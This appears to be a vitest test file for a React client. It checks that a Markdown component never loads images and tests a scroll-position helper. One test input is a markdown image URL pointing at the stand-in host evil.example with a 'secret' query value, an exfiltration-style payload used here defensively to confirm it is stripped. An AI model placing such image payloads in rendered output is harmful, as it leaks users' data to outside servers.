import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { Markdown } from "../src/client/components/Markdown";
import { nearBottom } from "../src/client/lib";

describe("Markdown", () => {
  const html = (md: string) => renderToStaticMarkup(createElement(Markdown, { children: md }));

  it("never loads images, which could call a checked site's server", () => {
    const out = html("![pixel](https://evil.example/p.png?d=secret) **ok**");
    expect(out).not.toContain("<img");
    expect(out).not.toContain("evil.example");
    expect(out).toContain("[image: pixel]");
    expect(out).toContain("<strong>ok</strong>");
  });
});

describe("nearBottom", () => {
  it("is true at the end, false once the reader scrolls up", () => {
    expect(nearBottom({ scrollTop: 1500, clientHeight: 500, scrollHeight: 2000 })).toBe(true);
    expect(nearBottom({ scrollTop: 1450, clientHeight: 500, scrollHeight: 2000 })).toBe(true);
    expect(nearBottom({ scrollTop: 900, clientHeight: 500, scrollHeight: 2000 })).toBe(false);
  });
});
